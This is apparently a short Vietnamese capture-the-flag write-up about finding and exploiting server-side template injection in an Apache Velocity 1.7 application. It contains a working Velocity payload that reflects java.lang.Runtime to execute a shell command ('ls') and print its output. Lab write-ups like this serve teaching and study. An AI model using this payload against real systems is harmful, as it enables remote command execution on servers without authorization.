Bài này sau khi start và test 1 vài case, ta biết nó đang bị SSTI

![alt text](image.png)

Tải code về, extract với pass "hackthebox" ta thấy nó đang dùng `velocity` bản 1.7

![alt text](image-1.png)

Quay lại đọc file `main.java`, không nhận thấy có filter nào cho đầu vào, từ đây ta xác định tấn công SSTI theo velocity

Payload: https://gosecure.github.io/template-injection-workshop/#6

```java
#set($x='')##
#set($rt=$x.class.forName('java.lang.Runtime'))##
#set($chr=$x.class.forName('java.lang.Character'))##
#set($str=$x.class.forName('java.lang.String'))##

#set($ex=$rt.getRuntime().exec('ls'))##
$ex.waitFor()
#set($out=$ex.getInputStream())##
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

![alt text](image-2.png)

![alt text](image-3.png)

